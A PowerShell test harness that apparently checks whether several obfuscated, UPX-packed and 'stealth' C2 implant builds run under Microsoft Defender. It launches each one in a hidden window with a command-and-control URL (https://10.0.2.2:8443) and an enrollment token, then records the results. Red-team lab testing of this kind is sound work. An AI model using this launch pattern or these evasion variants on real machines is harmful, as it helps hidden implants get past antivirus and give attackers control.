$ErrorActionPreference = "Continue"
$base = "C:\C2Test\defender"
$variants = @(
    "implant.exe",
    "implant-garbled.exe",
    "implant-garbled-upx.exe",
    "implant-stealth.exe",
    "implant-stealth-upx.exe"
)
$report = New-Object System.Collections.Generic.List[string]
function Add-Line([string]$s) { $report.Add($s); Write-Output $s }

foreach ($v in $variants) {
    $f = Join-Path $base $v
    if (-not (Test-Path $f) -or (Get-Item $f).Length -eq 0) {
        Add-Line "$v SKIP missing-or-empty"
        continue
    }
    $verOut = ""
    $verExit = $null
    try {
        $verOut = (& $f -version 2>&1 | Out-String).Trim()
        $verExit = $LASTEXITCODE
    } catch {
        $verOut = "version_error: $($_.Exception.Message)"
    }
    Add-Line "$v version_exit=$verExit version_out=$verOut"

    $log = Join-Path $base ("runtime-" + $v + ".log")
    Remove-Item -Force $log -ErrorAction SilentlyContinue
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $p = Start-Process -FilePath $f -ArgumentList @("-once", "-c2", "https://10.0.2.2:8443", "-token", "enr_test", "-log", $log) -PassThru -WindowStyle Hidden
    $exited = $true
    try { Wait-Process -Id $p.Id -Timeout 150 -ErrorAction Stop } catch { $exited = $false; Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }
    $sw.Stop()
    $code = ""
    if ($exited -and $p.HasExited) { $code = $p.ExitCode }
    $logText = "<missing>"
    if (Test-Path $log) {
        $raw = Get-Content $log -Raw -ErrorAction SilentlyContinue
        if ($raw) { $logText = ($raw.Trim() -replace "`r?`n", " | ") } else { $logText = "<empty>" }
    }
    Add-Line "$v run_exited=$exited exit_code=$code elapsed=$([int]$sw.Elapsed.TotalSeconds)s log=$logText"
}
Add-Line "RUNTIME_TEST_DONE"
$report | Set-Content -Path "C:\C2Test\runtime-result.txt" -Encoding UTF8
